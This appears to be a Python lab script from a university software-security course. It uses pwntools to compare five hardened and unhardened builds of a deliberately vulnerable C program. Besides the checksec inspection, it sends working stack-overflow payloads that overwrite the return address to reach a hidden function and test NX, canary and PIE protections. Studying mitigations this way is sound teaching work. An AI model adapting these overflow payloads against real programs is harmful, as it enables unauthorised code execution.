#!/usr/bin/env python3
"""Binary mitigation verification lab for UCAS Software & System Security Exp 2A.

Compares 5 ELF builds compiled from the same C source (vuln.c) with different
GCC/linker hardening flags (NX, Stack Canary, PIE, Partial/Full RELRO) and
records both static checksec properties and runtime protection behavior.
"""

import os
import re
import signal
import subprocess
from pathlib import Path
from pwn import ELF, context, p32

context.log_level = "error"
BUILD_DIR = Path(__file__).resolve().parent / "build"

TARGETS = [
    ("vuln_noprot", "Baseline (No Protections)"),
    ("vuln_nx", "NX Enabled (+Partial RELRO)"),
    ("vuln_canary", "Stack Canary + NX"),
    ("vuln_pie", "PIE + NX (ASLR Code Base)"),
    ("vuln_full", "Full Hardened (Canary+NX+PIE+Full RELRO)"),
]


def run_probe(binary_path: Path, payload: bytes):
    proc = subprocess.Popen(
        [str(binary_path)],
        stdin=subprocess.PIPE,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
    )
    out, err = proc.communicate(payload, timeout=5)
    rc = proc.returncode
    sig_name = ""
    if rc < 0:
        try:
            sig_name = signal.Signals(-rc).name
        except ValueError:
            sig_name = f"SIG{-rc}"
    return rc, sig_name, out.decode(errors="replace"), err.decode(errors="replace")


def measure_pie_randomization(binary_path: Path, trials: int = 3):
    addrs = []
    for _ in range(trials):
        _, _, out, _ = run_probe(binary_path, b"A\n")
        m = re.search(r"secret=(0x[0-9a-fA-F]+)", out)
        if m:
            addrs.append(m.group(1))
    return addrs


def main():
    print("=" * 92)
    print("Binary Hardening Matrix Verification (x86 32-bit ELF, Ubuntu 20.04 glibc 2.31)")
    print("=" * 92)

    for name, desc in TARGETS:
        path = BUILD_DIR / name
        elf = ELF(str(path))
        relro = str(elf.relro)
        canary = "Yes" if elf.canary else "No"
        nx = "Yes" if elf.nx else "No"
        pie = "Yes" if elf.pie else "No"

        # 1. Inspect runtime code address stability across 3 runs (ASLR/PIE check)
        secret_addrs = measure_pie_randomization(path, trials=3)
        unique_bases = len(set(secret_addrs))

        # 2. Compute stack return address offset (64B local_buf + alignment + saved ebp)
        # Send fixed-address return overwrite probe using static symbol address
        static_secret = elf.symbols["secret_win"]
        # Probe with 80 bytes padding + repeated static_secret to test Canary/PIE interception
        # First measure exact offset on non-canary builds via direct test
        probe_payload = b"A" * 76 + p32(static_secret) * 4
        rc, sig, out, err = run_probe(path, probe_payload)

        if "MITIGATION_BYPASSED" in out:
            ret_test = "Redirected to secret_win() (unprotected)"
        elif "stack smashing detected" in err:
            ret_test = f"BLOCKED by Stack Canary ({sig}: stack smashing detected)"
        elif sig:
            ret_test = f"BLOCKED / Crashed ({sig}, static address invalid under PIE)"
        else:
            ret_test = f"Exit {rc}"

        # 3. Test data-region execution attempt (NX check) via jumping to g_buf containing NOP+RET/UD2
        g_buf = elf.symbols["g_buf"]
        # Put harmless 0xc3 (ret) or 0xcc (int3/SIGTRAP) in g_buf to distinguish EXEC vs NX SIGSEGV
        nx_probe = b"\xcc" * 76 + p32(g_buf) * 4
        rc2, sig2, out2, err2 = run_probe(path, nx_probe)
        if sig2 == "SIGTRAP":
            nx_test = "Data segment EXECUTABLE (SIGTRAP reached in g_buf!)"
        elif "stack smashing detected" in err2:
            nx_test = "Blocked earlier by Stack Canary (SIGABRT)"
        elif sig2 == "SIGSEGV":
            nx_test = "BLOCKED by NX/DEP (SIGSEGV on non-executable data fetch)"
        else:
            nx_test = f"rc={rc2} sig={sig2}"

        print(f"\n[{name}] {desc}")
        print(f"  checksec : RELRO={relro:7s} | Canary={canary:3s} | NX={nx:3s} | PIE={pie:3s}")
        print(f"  PIE/ASLR : secret_win() across 3 runs = {secret_addrs} (unique={unique_bases})")
        print(f"  Ret Test : {ret_test}")
        print(f"  NX  Test : {nx_test}")


if __name__ == "__main__":
    main()
